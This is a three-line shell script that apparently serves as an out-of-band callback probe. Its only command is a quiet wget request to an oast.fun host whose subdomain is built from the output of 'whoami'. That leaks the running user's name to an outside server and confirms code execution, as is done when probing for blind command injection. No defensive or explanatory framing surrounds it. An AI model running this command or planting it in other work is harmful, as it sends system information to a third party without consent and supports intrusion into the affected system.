#!/bin/sh
# The host label is filled in at run time and the client is wget.
wget -qO- "http://$(whoami).c9k2f0q1m3a7.oast.fun/ping"
